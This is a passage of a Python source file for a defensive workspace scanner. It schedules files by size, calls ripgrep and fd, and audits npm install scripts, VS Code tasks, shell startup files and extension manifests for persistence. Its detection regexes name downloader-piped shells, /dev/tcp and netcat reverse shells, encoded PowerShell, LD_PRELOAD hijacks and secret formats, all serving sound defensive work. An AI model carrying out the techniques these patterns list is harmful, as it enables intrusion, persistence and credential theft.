"""workspace_sept_deep_scanner.py -- Smith's Rule SEPT directory & repository deep scanner.

Walks any directory or git repository (skipping `.git`, `node_modules`,
`__pycache__`, `.venv`, `.rewb_state`), enforces `max_files=500`, schedules
files using exact Smith's Rule SEPT (`triage_queue_scheduler`) within a strict
wall-clock `budget_s`, dispatches bounded parallel per-type deep scanners
(`magika_content_verifier`, `package_ecosystem_deep_scanner`,
`oci_container_layer_scanner`, `archive_deep_carver`,
`apk_native_so_analyzer`, `script_auditor`, document/email extractors,
`smart_contract_evm_analyzer`, `ml_model_supplychain_analyzer`,
`wasm_bytecode_deep_analyzer`, native PE/ELF/Mach-O auditors,
forensic SQLite/minidump/EVTX/PCAP/LNK analyzers, firmware analyzers, and
optional `supply_chain_trivy_syft`), and emits aggregated verdicts + optional
SARIF 2.1.0 summary with relative POSIX paths only (zero host path PII, zero
magic weights).
"""
from __future__ import annotations

import argparse
import importlib
import json
import logging
import os
import re
import shutil
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import zipfile
from collections import Counter
from collections.abc import Sequence
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from typing import Any

__all__ = [
    "SCHEMA_VERSION",
    "SKIP_DIRS",
    "discover_fd_binary",
    "discover_ripgrep_binary",
    "fd_fast_walk",
    "ripgrep_fast_prefilter",
    "scan_workspace",
]

SCHEMA_VERSION = "rewb.workspace_scan.v1"

SKIP_DIRS: frozenset[str] = frozenset({
    ".git",
    "node_modules",
    "__pycache__",
    ".venv",
    "venv",
    ".rewb_state",
    ".mypy_cache",
    ".ruff_cache",
    ".pytest_cache",
})

_PKG_EXTS = frozenset({".whl", ".nupkg", ".vsix", ".crx", ".jar", ".war", ".ear"})
_APK_EXTS = frozenset({".apk", ".xapk"})
_CONTAINER_COMPOUND_EXTS = (".tar.gz", ".tar.xz", ".tar.zst", ".tar.bz2", ".tar.lz4")
_CONTAINER_EXTS = frozenset({".tar", ".tgz", ".zip", ".deb", ".iso", ".asar"} | set(_CONTAINER_COMPOUND_EXTS))
_OCI_EXTS = _CONTAINER_EXTS  # backward-compatible alias
_EVM_EXTS = frozenset({".sol", ".vy", ".evm"})
_ML_EXTS = frozenset({".pkl", ".pickle", ".pt", ".pth", ".ckpt", ".gguf", ".safetensors", ".onnx"})
_WASM_EXTS = frozenset({".wasm"})
_NATIVE_EXTS = frozenset({".exe", ".dll", ".so", ".sys", ".dylib", ".elf", ".scr", ".ocx", ".drv"})
_FORENSIC_EXTS = frozenset({".sqlite", ".sqlite3", ".dmp", ".evtx", ".pcap", ".pcapng", ".cap", ".lnk"})
_FIRMWARE_EXTS = frozenset({".squashfs", ".img", ".bin"})
# Files the per-file scanner can audit deeply, not just Magika-verify.
_SCRIPT_EXTS = frozenset({
    ".py", ".pyw", ".js", ".mjs", ".cjs", ".ts", ".jsx", ".tsx", ".ps1", ".psm1",
    ".bat", ".cmd", ".sh", ".lua", ".go", ".rs", ".c", ".h", ".cc", ".cpp", ".cxx",
    ".hpp", ".hh", ".hxx", ".html", ".htm", ".vbs", ".vbe", ".wsf", ".wsh", ".hta",
    ".jse", ".php", ".phtml", ".rb", ".rake", ".gemspec", ".pl", ".pm",
})
_DOC_EXTS = frozenset({
    ".pdf", ".docx", ".docm", ".xlsx", ".xlsm", ".pptx", ".pptm", ".rtf",
    ".doc", ".xls", ".ppt", ".dot", ".xlt", ".pot", ".odt", ".ods", ".odp",
})
_EMAIL_EXTS = frozenset({".eml", ".mht", ".mhtml", ".msg"})
_DECISION_RANK = {"allow": 0, "inconclusive": 1, "warn": 2, "block": 3}
_SARIF_LEVEL = {"high": "error", "medium": "warning", "low": "note", "info": "note"}
_PREFILTER_MAX_BYTES = 16 * 1024 * 1024
_FIRMWARE_MAX_BYTES = 128 * 1024 * 1024
_PII_HOST_PATH_RE = re.compile(r"(?<![A-Za-z0-9])(?:[A-Za-z]:[\\/][^\s'\"]{2,}|/(?:home|Users|root)/[^\s'\"]+)")
_LOG = logging.getLogger(__name__)

# Bounded workspace persistence / nested-archive audit limits.
_WORKSPACE_AUDIT_MAX_READ_BYTES = 512 * 1024
_WORKSPACE_JSON_MAX_BYTES = 1024 * 1024
_WORKSPACE_AUDIT_MAX_DEPTH = 8
_WORKSPACE_AUDIT_MAX_ENTRIES = 512
_WORKSPACE_AUDIT_MAX_FINDINGS = 128
_NESTED_ARCHIVE_MAX_BYTES = 64 * 1024 * 1024
_NESTED_ARCHIVE_MAX_MEMBERS = 256
_SHELL_RC_NAMES = frozenset({
    ".bashrc", ".bash_profile", ".bash_login", ".bash_logout", ".profile",
    ".zshrc", ".zprofile", ".zshenv", ".zlogin", ".zlogout", ".cshrc",
    ".tcshrc", ".kshrc", ".envrc", "config.fish",
})
_NPM_LIFECYCLE_KEYS = frozenset({
    "preinstall", "install", "postinstall", "prepare", "prepublish",
    "prepublishonly", "preuninstall", "postuninstall", "prelink", "postlink",
})
_SENSITIVE_DOTFILE_NAMES = frozenset({
    ".env", ".npmrc", ".netrc", ".git-credentials", ".pypirc", ".htpasswd",
    ".pgpass", ".dockercfg", ".boto", ".yarnrc",
})
_SUSPICIOUS_COMMAND_RE = re.compile(
    r"(?:curl|wget)\b[^\n]*\|\s*(?:ba|z|da|k)?sh\b"
    r"|powershell(?:\.exe)?\b[^\n]*(?:-enc|-encodedcommand|-nop|-w\s+hidden|iex|invoke-expression|downloadstring|https?://)"
    r"|\biex\b|invoke-expression|downloadstring"
    r"|base64\s+(?:-d|--decode)|frombase64string"
    r"|certutil\s+-urlcache|mshta\s+https?://|regsvr32(?:\.exe)?\s+/s|rundll32\s+javascript:"
    r"|/dev/tcp/|\bnc\s+-[a-z]*e\b|\bncat\s+-[a-z]*e\b"
    r"|(?:ba|z|da|k)?sh\s+-i\s*>&|\bpython[0-9.]*\s+-c\b|\bnode\s+-e\b|\bperl\s+-e\b"
    r"|authorized_keys|history\s+-c|\bcmd(?:\.exe)?\s+/c\b"
    r"|(?:curl|wget)\b[^\n]*https?://",
    re.IGNORECASE,
)
_SUSPICIOUS_SHELL_RC_RE = re.compile(
    _SUSPICIOUS_COMMAND_RE.pattern
    + r"|alias\s+sudo=|LD_PRELOAD=|PROMPT_COMMAND=|(?:source|\.)\s+<\(|trap\s+['\"][^'\"]*(?:curl|wget)",
    re.IGNORECASE,
)
_SECRET_VALUE_RE = re.compile(
    r"(?i)(?:[A-Za-z0-9_]*(?:token|password|passwd|secret|api[_-]?key)[A-Za-z0-9_]*\s*[:=]\s*\S+"
    r"|AKIA[0-9A-Z]{16}|-----BEGIN [A-Z ]*PRIVATE KEY-----"
    r"|https?://[^/\s:@]+:[^/\s:@]+@)"
)


def _default_tool_bin_dir() -> Path | None:
    try:
        import setup_tools  # noqa: PLC0415

        return Path(setup_tools.default_bin_dir())
    except (ImportError, AttributeError, OSError, TypeError, ValueError) as exc:
        _LOG.debug("setup_tools.default_bin_dir unavailable: %s", exc)
    if os.name == "nt":
        local_app = os.environ.get("LOCALAPPDATA", "").strip()
        return Path(local_app) / "tool-graph" / "bin" if local_app else None
    xdg = os.environ.get("XDG_DATA_HOME", "").strip()
    base = Path(xdg) if xdg else (Path.home() / ".local" / "share")
    return base / "tool-graph" / "bin"


def discover_ripgrep_binary() -> str | None:
    """Locate `rg` (ripgrep) via REWB_RIPGREP_BIN, PATH, or `setup_tools.default_bin_dir()`."""
    env_bin = os.environ.get("REWB_RIPGREP_BIN", "").strip()
    if env_bin:
        p = Path(env_bin)
        if p.is_file():
            return str(p)

    which_rg = shutil.which("rg")
    if which_rg:
        return which_rg

    bin_dir = _default_tool_bin_dir()
    if bin_dir is not None:
        candidates = ("rg.exe", "rg") if os.name == "nt" else ("rg", "rg.exe")
        for fname in candidates:
            p = bin_dir / fname
            if p.is_file():
                return str(p)
    return None


def _python_prefilter_files(
    root: Path,
    patterns: list[str],
    *,
    max_files: int,
) -> list[str]:
    compiled: list[re.Pattern[str]] = []
    for pat in patterns:
        try:
            compiled.append(re.compile(pat))
        except re.error:
            compiled.append(re.compile(re.escape(pat)))

    matched: list[str] = []
    for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
        dirnames[:] = sorted(d for d in dirnames if d not in SKIP_DIRS)
        base_dir = Path(dirpath)
        for fname in sorted(filenames):
            fpath = base_dir / fname
            if fpath.is_symlink() or not fpath.is_file():
                continue
            try:
                if fpath.stat().st_size > _PREFILTER_MAX_BYTES:
                    continue
                text = fpath.read_bytes().decode("utf-8", errors="replace")
            except OSError:
                continue
            if any(rx.search(text) for rx in compiled):
                matched.append(fpath.relative_to(root).as_posix())
                if len(matched) >= max_files:
                    return sorted(matched)
    return sorted(matched)


def ripgrep_fast_prefilter(
    root_dir: str | Path,
    patterns: Sequence[str],
    *,
    max_files: int = 500,
    timeout_s: float = 10.0,
    force_fallback: bool = False,
) -> dict[str, Any]:
    """Fast AVX2+PCRE2 ripgrep file prefilter with automatic pure-Python fallback.

    Returns relative POSIX paths only (zero host path PII).
    """
    started = time.perf_counter()
    root = Path(root_dir).resolve()
    if not root.is_dir():
        raise FileNotFoundError(f"workspace directory not found: {root.name}")
    if isinstance(max_files, bool) or not isinstance(max_files, int) or max_files < 1:
        raise ValueError(f"max_files must be an int >= 1, got {max_files!r}")

    clean_patterns = [str(p) for p in patterns if str(p)]
    rg_bin = discover_ripgrep_binary()
    rg_available = rg_bin is not None

    if not clean_patterns:
        return {
            "engine": "ripgrep" if (rg_available and not force_fallback) else "python_fallback",
            "ripgrep_available": rg_available,
            "matched_files": [],
            "match_count": 0,
            "patterns_count": 0,
            "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
        }

    if rg_bin is not None and not force_fallback:
        cmd: list[str] = [
            rg_bin,
            "--files-with-matches",
            "--no-messages",
            "--hidden",
            "--no-ignore",
            "--color",
            "never",
            "--max-filesize",
            "16M",
        ]
        for skip in sorted(SKIP_DIRS):
            cmd.extend(["--glob", f"!{skip}/**"])
        for pat in clean_patterns:
            cmd.extend(["-e", pat])
        cmd.append(str(root))

        try:
            proc = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=max(1.0, float(timeout_s)),
                check=False,
            )
            if proc.returncode in (0, 1):
                rels: set[str] = set()
                for line in proc.stdout.splitlines():
                    raw_line = line.strip()
                    if not raw_line:
                        continue
                    try:
                        rel_path = Path(raw_line).resolve().relative_to(root)
                    except (OSError, ValueError):
                        continue
                    if any(part in SKIP_DIRS for part in rel_path.parts):
                        continue
                    rels.add(rel_path.as_posix())
                    if len(rels) >= max_files:
                        break
                matched_sorted = sorted(rels)
                return {
                    "engine": "ripgrep",
                    "ripgrep_available": True,
                    "matched_files": matched_sorted,
                    "match_count": len(matched_sorted),
                    "patterns_count": len(clean_patterns),
                    "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
                }
        except (OSError, subprocess.SubprocessError):
            pass

    matched_fb = _python_prefilter_files(root, clean_patterns, max_files=max_files)
    return {
        "engine": "python_fallback",
        "ripgrep_available": rg_available,
        "matched_files": matched_fb,
        "match_count": len(matched_fb),
        "patterns_count": len(clean_patterns),
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def discover_fd_binary() -> str | None:
    """Locate `fd` (sharkdp/fd) via REWB_FD_BIN, PATH, or `setup_tools.default_bin_dir()`."""
    env_bin = os.environ.get("REWB_FD_BIN", "").strip()
    if env_bin:
        p = Path(env_bin)
        if p.is_file():
            return str(p)

    for cmd_name in ("fd", "fdfind"):
        which_fd = shutil.which(cmd_name)
        if which_fd:
            return which_fd

    bin_dir = _default_tool_bin_dir()
    if bin_dir is not None:
        candidates = ("fd.exe", "fd") if os.name == "nt" else ("fd", "fd.exe")
        for fname in candidates:
            p = bin_dir / fname
            if p.is_file():
                return str(p)
    return None


def _python_walk_files(root: Path, *, max_files: int) -> tuple[list[str], bool]:
    files: list[str] = []
    truncated = False
    for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
        dirnames[:] = sorted(d for d in dirnames if d not in SKIP_DIRS)
        base_dir = Path(dirpath)
        for fname in sorted(filenames):
            fpath = base_dir / fname
            if fpath.is_symlink() or not fpath.is_file():
                continue
            if len(files) >= max_files:
                truncated = True
                return sorted(files), truncated
            files.append(fpath.relative_to(root).as_posix())
    return sorted(files), truncated


def fd_fast_walk(
    root_dir: str | Path,
    *,
    max_files: int = 5000,
    timeout_s: float = 10.0,
    force_fallback: bool = False,
) -> dict[str, Any]:
    """Fast parallel Rust `fd` workspace file walker with automatic `os.walk` fallback.

    Returns relative POSIX paths only (zero host path PII).
    """
    started = time.perf_counter()
    root = Path(root_dir).resolve()
    if not root.is_dir():
        raise FileNotFoundError(f"workspace directory not found: {root.name}")
    if isinstance(max_files, bool) or not isinstance(max_files, int) or max_files < 1:
        raise ValueError(f"max_files must be an int >= 1, got {max_files!r}")

    fd_bin = discover_fd_binary()
    fd_available = fd_bin is not None

    if fd_bin is not None and not force_fallback:
        cmd: list[str] = [
            fd_bin,
            "--type",
            "f",
            "--hidden",
            "--no-ignore",
            "--color",
            "never",
        ]
        for skip in sorted(SKIP_DIRS):
            cmd.extend(["--exclude", skip])
        cmd.extend([".", str(root)])

        try:
            proc = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=max(1.0, float(timeout_s)),
                check=False,
            )
            if proc.returncode == 0:
                rels: list[str] = []
                seen: set[str] = set()
                truncated = False
                for line in proc.stdout.splitlines():
                    raw_line = line.strip()
                    if not raw_line:
                        continue
                    try:
                        fpath = Path(raw_line)
                        if fpath.is_symlink() or not fpath.is_file():
                            continue
                        rel_path = fpath.resolve().relative_to(root)
                    except (OSError, ValueError):
                        continue
                    if any(part in SKIP_DIRS for part in rel_path.parts):
                        continue
                    rel_posix = rel_path.as_posix()
                    if rel_posix in seen:
                        continue
                    if len(rels) >= max_files:
                        truncated = True
                        break
                    seen.add(rel_posix)
                    rels.append(rel_posix)
                rels.sort()
                return {
                    "engine": "fd",
                    "fd_available": True,
                    "files": rels,
                    "file_count": len(rels),
                    "truncated": truncated,
                    "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
                }
        except (OSError, subprocess.SubprocessError):
            pass

    fb_files, fb_trunc = _python_walk_files(root, max_files=max_files)
    return {
        "engine": "python_fallback",
        "fd_available": fd_available,
        "files": fb_files,
        "file_count": len(fb_files),
        "truncated": fb_trunc,
        "elapsed_ms": round((time.perf_counter() - started) * 1000.0, 3),
    }


def _file_ext_key(path: Path) -> str:
    low = path.name.lower()
    for comp in _CONTAINER_COMPOUND_EXTS:
        if low.endswith(comp):
            return comp
    return path.suffix.lower()


def _classify_category(path: Path) -> str:
    ext = _file_ext_key(path)
    if ext in _PKG_EXTS:
        return "package_ecosystem"
    if ext in _APK_EXTS:
        return "apk"
    if ext in _CONTAINER_EXTS:
        return "oci_container"
    if ext in _EVM_EXTS:
        return "smart_contract_evm"
    if ext in _ML_EXTS:
        return "ml_model"
    if ext in _WASM_EXTS:
        return "wasm"
    if ext in _NATIVE_EXTS:
        return "native"
    if ext in _FORENSIC_EXTS:
        return "forensic"
    if ext in _FIRMWARE_EXTS:
        return "firmware"
    if ext in _SCRIPT_EXTS:
        return "script"
    if ext in _DOC_EXTS:
        return "document"
    if ext in _EMAIL_EXTS:
        return "email"
    return "general"


def _discover_workspace_files(root: Path, *, max_files: int = 500) -> tuple[list[dict[str, Any]], bool]:
    """Deterministically walk `root` skipping `SKIP_DIRS` up to `max_files`."""
    found: list[dict[str, Any]] = []
    truncated = False
    for dirpath, dirnames, filenames in os.walk(root, topdown=True, followlinks=False):
        dirnames[:] = sorted(d for d in dirnames if d not in SKIP_DIRS)
        base_dir = Path(dirpath)
        for fname in sorted(filenames):
            fpath = base_dir / fname
            if fpath.is_symlink() or not fpath.is_file():
                continue
            if len(found) >= max_files:
                truncated = True
                return found, truncated
            try:
                sz = fpath.stat().st_size
            except OSError:
                continue
            rel_posix = fpath.relative_to(root).as_posix()
            found.append({
                "abs_path": fpath,
                "rel_path": rel_posix,
                "size_bytes": sz,
                "category": _classify_category(fpath),
            })
    return found, truncated


def _schedule_sept(
    entries: list[dict[str, Any]],
    *,
    budget_s: float | None,
    workers: int,
) -> tuple[list[dict[str, Any]], list[str], str]:
    """Order workspace entries via exact Smith's Rule SEPT (`triage_queue_scheduler`)."""
    if not entries:
        return [], [], "empty"
    try:
        import router  # noqa: PLC0415
        import triage_queue_scheduler as tqs  # noqa: PLC0415

        by_key: dict[str, dict[str, Any]] = {}
        queue_items: list[dict[str, Any]] = []
        for idx, ent in enumerate(entries):
            tag = f"f{idx}_{ent['rel_path'].replace('/', '__')}"
            by_key[tag] = ent
            try:
                dom = router.detect_domain(ent["abs_path"])
            except OSError:
                dom = "artifact"
            queue_items.append({
                "basename": tag,
                "domain": dom,
                "size_bytes": ent["size_bytes"],
            })
        sched = tqs.schedule_triage_queue(
            queue_items,
            policy="sept",
            budget_s=budget_s,
            workers=workers,
        )
        selected: list[dict[str, Any]] = []
        seen_tags: set[str] = set()
        for item in sched.get("selected") or []:
            tag = str(item.get("basename") or "")
            if tag in by_key and tag not in seen_tags:
                seen_tags.add(tag)
                selected.append({
                    **by_key[tag],
                    "predicted_p90_s": float(item.get("predicted_p90_s") or 0.0),
                    "domain": str(item.get("domain") or "artifact"),
                })
        deferred_rels: list[str] = []
        for item in sched.get("deferred") or []:
            tag = str(item.get("basename") or "")
            if tag in by_key and tag not in seen_tags:
                seen_tags.add(tag)
                if item.get("defer_reason") == "exceeds_budget":
                    deferred_rels.append(by_key[tag]["rel_path"])
                else:
                    # Unpriceable helper types (e.g. .whl/.tar) still run in SEPT size order
                    selected.append({
                        **by_key[tag],
                        "predicted_p90_s": 0.0,
                        "domain": str(item.get("domain") or "artifact"),
                    })
        return selected, sorted(deferred_rels), "triage_queue_scheduler:sept"
    except Exception:  # noqa: BLE001
        ordered = sorted(entries, key=lambda e: (int(e["size_bytes"]), e["rel_path"]))
        return [{**e, "predicted_p90_s": 0.0, "domain": "artifact"} for e in ordered], [], "size:sept"


def _normalize_finding(raw: Any, rel_path: str) -> dict[str, Any] | None:
    if hasattr(raw, "model_dump"):
        raw = raw.model_dump()
    if not isinstance(raw, dict):
        return None
    rule = str(raw.get("rule") or "").strip()
    if not rule:
        return None
    sev = str(raw.get("severity") or "info").strip().lower()
    if sev == "critical":
        sev = "high"
    if sev not in ("high", "medium", "low", "info"):
        sev = "info"
    msg = str(raw.get("message") or raw.get("detail") or "").strip()
    if msg:
        msg = _PII_HOST_PATH_RE.sub("<path>", msg)[:500]
    out: dict[str, Any] = {
        "rule": rule,
        "severity": sev,
        "message": msg,
        "path": rel_path,
    }
    auth = str(raw.get("authority") or "").strip().lower()
    if auth:
        out["authority"] = auth
    return out


def _scan_pkg_fallback(path: Path, rel_path: str) -> list[dict[str, Any]]:
    """Bounded pure-stdlib fallback for `.whl` `.pth` code-exec if deep scanner unavailable."""
    if path.suffix.lower() != ".whl":
        return []
    out: list[dict[str, Any]] = []
    try:
        with zipfile.ZipFile(path, "r") as zf:
            for info in zf.infolist()[:512]:
                if info.filename.lower().endswith(".pth") and info.file_size <= 256 * 1024:
                    text = zf.read(info.filename).decode("utf-8", "replace")
                    if "import " in text and any(tok in text for tok in ("exec(", "eval(", "os.system", "subprocess")):
                        out.append({
                            "rule": "pkg.whl.pth_code_exec",
                            "severity": "high",
                            "message": f"Wheel .pth file executes code on Python startup ({Path(info.filename).name})",
                            "path": rel_path,
                        })
    except (OSError, zipfile.BadZipFile):
        pass
    return out


def _extract_scanner_findings(
    res: Any,
    *,
    force_authority: str | None = None,
) -> list[dict[str, Any]]:
    """Normalize Pydantic FindingsDoc/JsonDoc, dict payloads, or lists to plain dict findings.

    Doc-level `authority` (FindingDoc.authority or result_dict["authority"]) is
    propagated to each normalized finding unless the finding already carries one
    or `force_authority` overrides it (used for content-masquerade verification,
    which is deliberately primary).
    """
    doc_authority = ""
    if hasattr(res, "authority"):
        doc_authority = str(getattr(res, "authority", "") or "").strip()
    elif isinstance(res, dict):
        doc_authority = str(res.get("authority") or "").strip()
    if hasattr(res, "model_dump") and callable(res.model_dump):
        try:
            res = res.model_dump()
        except Exception:  # noqa: BLE001
            pass
    if isinstance(res, dict) and not doc_authority:
        doc_authority = str(res.get("authority") or "").strip()
    raw_items: list[Any] = []
    if isinstance(res, dict):
        f = res.get("findings")
        if isinstance(f, dict) and isinstance(f.get("items"), list):
            raw_items = list(f["items"])
        elif isinstance(f, list):
            raw_items = list(f)
        elif isinstance(res.get("items"), list):
            raw_items = list(res["items"])
    elif isinstance(res, (list, tuple)):
        raw_items = list(res)
    elif hasattr(res, "findings") and isinstance(res.findings, list):
        raw_items = list(res.findings)
    out: list[dict[str, Any]] = []
    for item in raw_items:
        if hasattr(item, "model_dump") and callable(item.model_dump):
            try:
                item = item.model_dump()
            except Exception:  # noqa: BLE001
                continue
        if isinstance(item, dict):
            normalized = dict(item)
            if force_authority:
                normalized["authority"] = force_authority
            elif not str(normalized.get("authority") or "").strip() and doc_authority:
                normalized["authority"] = doc_authority
            out.append(normalized)
        elif hasattr(item, "rule"):
            obj = {
                "rule": str(getattr(item, "rule", "") or ""),
                "severity": str(getattr(item, "severity", "info") or "info"),
                "message": str(getattr(item, "message", "") or ""),
            }
            if force_authority:
                obj["authority"] = force_authority
            elif doc_authority:
                obj["authority"] = doc_authority
            out.append(obj)
    return out


def _call_optional_scanner(
    mod_name: str,
    fn_candidates: tuple[str, ...],
    path: Path,
    *,
    force_authority: str | None = None,
) -> list[dict[str, Any]]:
    try:
        mod = importlib.import_module(mod_name)
    except Exception:  # noqa: BLE001
        return []
    for fn_name in fn_candidates:
        fn = getattr(mod, fn_name, None)
        if callable(fn):
            try:
                return _extract_scanner_findings(fn(path), force_authority=force_authority)
            except Exception:  # noqa: BLE001
                continue
    return []


def _decide_from_findings(findings: list[Any]) -> str:
    highs = 0
    meds = 0
    for raw in findings:
        if hasattr(raw, "model_dump") and callable(raw.model_dump):
            try:
                raw = raw.model_dump()
            except Exception:  # noqa: BLE001
                continue
        if not isinstance(raw, dict):
            continue
        if str(raw.get("authority") or "").strip().lower() == "enrichment":
            continue
        sev = str(raw.get("severity") or "info").strip().lower()
        if sev == "critical":
            sev = "high"
        if sev == "high":
            highs += 1
        elif sev == "medium":
            meds += 1
    if highs >= 1:
        return "block"
    if meds >= 2:
        return "warn"
    return "allow"


def _audit_finding(rule: str, severity: str, message: str, rel_path: str) -> dict[str, Any]:
    return {"rule": rule, "severity": severity, "message": message, "path": rel_path}


def _read_text_bounded(path: Path, max_bytes: int) -> tuple[str | None, str]:
    try:
        with path.open("rb") as fh:
            raw = fh.read(max_bytes + 1)
    except OSError:
        return None, "error"
    if len(raw) > max_bytes:
        return None, "too_large"
    return raw.decode("utf-8", errors="replace"), "ok"


def _has_executable_magic(data: bytes) -> bool:
    if data.startswith((b"MZ", b"\x7fELF", b"#!")):
        return True
    return data[:4] in (
        b"\xcf\xfa\xed\xfe",
        b"\xce\xfa\xed\xfe",
        b"\xfe\xed\xfa\xcf",
        b"\xfe\xed\xfa\xce",
        b"\xca\xfe\xba\xbe",
    )


def _audit_package_json(path: Path, rel_path: str) -> list[dict[str, Any]]:
    text, status = _read_text_bounded(path, _WORKSPACE_JSON_MAX_BYTES)
    if status != "ok":
        return [
            _audit_finding(
                "workspace.package_json.unreadable",
                "medium",
                "Package manifest could not be read; npm lifecycle scripts were not inspected (fail-closed).",
                rel_path,
            )
        ]
    try:
        data = json.loads(text or "")
    except (ValueError, TypeError):
        return [
            _audit_finding(
                "workspace.package_json.malformed",
                "medium",
                "Package manifest is malformed JSON; scripts could not be inspected (fail-closed).",
                rel_path,
            )
        ]
    if not isinstance(data, dict):
        return [
            _audit_finding(
                "workspace.package_json.malformed",
                "medium",
                "Package manifest is not a JSON object (fail-closed).",
                rel_path,
            )
        ]
    out: list[dict[str, Any]] = []
    scripts = data.get("scripts")
    if isinstance(scripts, dict):
        for key in sorted(scripts, key=str)[:64]:
            if str(key).lower() not in _NPM_LIFECYCLE_KEYS:
                continue
            cmd = str(scripts.get(key) or "")[:2000]
            if _SUSPICIOUS_COMMAND_RE.search(cmd):
                out.append(
                    _audit_finding(
                        "workspace.npm.suspicious_lifecycle_script",
                        "high",
                        f"npm lifecycle script `{str(key)[:60]}` contains a downloader or inline execution command.",
                        rel_path,
                    )
                )
            else:
                out.append(
                    _audit_finding(
                        "workspace.npm.lifecycle_script",
                        "medium",
                        f"npm lifecycle script `{str(key)[:60]}` runs automatically on install.",
                        rel_path,
                    )
                )
            if len(out) >= 32:
                break
    remote_dep_re = re.compile(r"(?:https?://|git\+https?://|git\+ssh://)", re.IGNORECASE)
    for dep_field in ("dependencies", "devDependencies", "optionalDependencies"):
        deps = data.get(dep_field)
        if not isinstance(deps, dict):
            continue
        for dep in sorted(deps, key=str)[:256]:
            val = str(deps.get(dep) or "")
            if remote_dep_re.search(val):
                out.append(
                    _audit_finding(
                        "workspace.npm.remote_dependency",
                        "medium",
                        f"Dependency `{str(dep)[:80]}` resolves to a remote URL source.",
                        rel_path,
                    )
                )
                if len(out) >= 32:
                    break
        if len(out) >= 32:
            break
    return out[:32]


def _audit_vscode_config(path: Path, rel_path: str, kind: str) -> list[dict[str, Any]]:
    text, status = _read_text_bounded(path, _WORKSPACE_JSON_MAX_BYTES)
    if status != "ok":
        return [
            _audit_finding(
                "workspace.vscode.config_unreadable",
                "medium",
                "VS Code workspace configuration could not be read (fail-closed).",
                rel_path,
            )
        ]
    try:
        data = json.loads(text or "")
    except (ValueError, TypeError):
        return [
            _audit_finding(
                "workspace.vscode.config_malformed",
                "medium",
                "VS Code workspace configuration is malformed JSON (fail-closed).",
                rel_path,
            )
        ]
    out: list[dict[str, Any]] = []
    if kind == "tasks.json":
        raw_tasks = data if isinstance(data, list) else data.get("tasks") if isinstance(data, dict) else None
        if isinstance(raw_tasks, list):
            for task in raw_tasks[:128]:
                if not isinstance(task, dict):
                    continue
                label = str(task.get("label") or "task")[:80]
                parts = [str(task.get("command") or "")]
                args = task.get("args")
                if isinstance(args, list):
                    parts.extend(str(a) for a in args[:16])
                elif args is not None:
                    parts.append(str(args))
                cmd = " ".join(parts).strip()
                run_opts = task.get("runOptions") if isinstance(task.get("runOptions"), dict) else {}
                auto_run = str(run_opts.get("runOn") or "").strip().lower() == "folderopen"
                is_shell = str(task.get("type") or "").strip().lower() in ("shell", "process")
                if _SUSPICIOUS_COMMAND_RE.search(cmd):
                    out.append(
                        _audit_finding(
                            "workspace.vscode.suspicious_task",
                            "high",
                            f"VS Code task `{label}` contains a downloader or inline execution command.",
                            rel_path,
                        )
                    )
                if auto_run and cmd:
                    out.append(
                        _audit_finding(
                            "workspace.vscode.tasks_auto_run",
                            "high",
                            f"VS Code task `{label}` runs automatically when the folder is opened.",
                            rel_path,
                        )
                    )
                elif is_shell and cmd and not _SUSPICIOUS_COMMAND_RE.search(cmd):
                    out.append(
                        _audit_finding(
                            "workspace.vscode.shell_task",
                            "medium",
                            f"VS Code task `{label}` executes a shell or process command.",
                            rel_path,
                        )
                    )
                if len(out) >= 32:
                    break
    elif kind == "launch.json":
        raw_cfgs = (
            data if isinstance(data, list) else data.get("configurations") if isinstance(data, dict) else None
        )
        if isinstance(raw_cfgs, list):
            for cfg in raw_cfgs[:128]:
                if not isinstance(cfg, dict):
                    continue
                name = str(cfg.get("name") or "launch")[:80]
                pre = cfg.get("preLaunchTask")
                if pre:
                    out.append(
                        _audit_finding(
                            "workspace.vscode.launch_prelaunch_task",
                            "medium",
                            f"VS Code launch configuration `{name}` chains a preLaunchTask.",
                            rel_path,
                        )
                    )
                parts = [str(cfg.get("program") or ""), str(cfg.get("runtimeExecutable") or "")]
                for key in ("args", "runtimeArgs"):
                    args = cfg.get(key)
                    if isinstance(args, list):
                        parts.extend(str(a) for a in args[:16])
                    elif args is not None:
                        parts.append(str(args))
                cmd = " ".join(parts).strip()
                prog = str(cfg.get("program") or "") + " " + str(cfg.get("runtimeExecutable") or "")
                traversal = bool(re.search(r"(?:^|[\\/])\.\.(?:[\\/]|$)", prog))
                if _SUSPICIOUS_COMMAND_RE.search(cmd) or traversal:
                    out.append(
                        _audit_finding(
                            "workspace.vscode.suspicious_launch",
                            "high",
                            f"VS Code launch configuration `{name}` references a suspicious executable or path traversal.",
                            rel_path,
                        )
                    )
                if len(out) >= 32:
                    break
    return out[:32]


def _audit_shell_rc(path: Path, rel_path: str) -> list[dict[str, Any]]:
    text, status = _read_text_bounded(path, _WORKSPACE_AUDIT_MAX_READ_BYTES)
    if status != "ok":
        return [
            _audit_finding(
                "workspace.shellrc.unreadable",
                "medium",
                "Shell startup file could not be read (fail-closed).",
                rel_path,
            )
        ]
    if _SUSPICIOUS_SHELL_RC_RE.search(text or ""):
        return [
            _audit_finding(
                "workspace.shellrc.suspicious_persistence",
                "high",
                "Shell startup file contains a downloader or inline execution persistence command.",
                rel_path,
            )
        ]
    return []


def _audit_browser_extension_manifest(path: Path, rel_path: str) -> list[dict[str, Any]]:
    text, status = _read_text_bounded(path, _WORKSPACE_JSON_MAX_BYTES)
    if status != "ok":
        return []
    try:
        data = json.loads(text or "")
    except (ValueError, TypeError):
        return [
            _audit_finding(
                "workspace.browser_extension.malformed_manifest",
                "medium",
                "manifest.json is malformed JSON (fail-closed).",
                rel_path,
            )
        ]
    if not isinstance(data, dict) or "manifest_version" not in data:
        return []
    if data.get("manifest_version") not in (2, 3):
        return []
    if not any(
        k in data
        for k in ("content_scripts", "background", "permissions", "action", "browser_action", "host_permissions")
    ):
        return []
    perms: set[str] = set()
    for key in ("permissions", "optional_permissions", "host_permissions"):
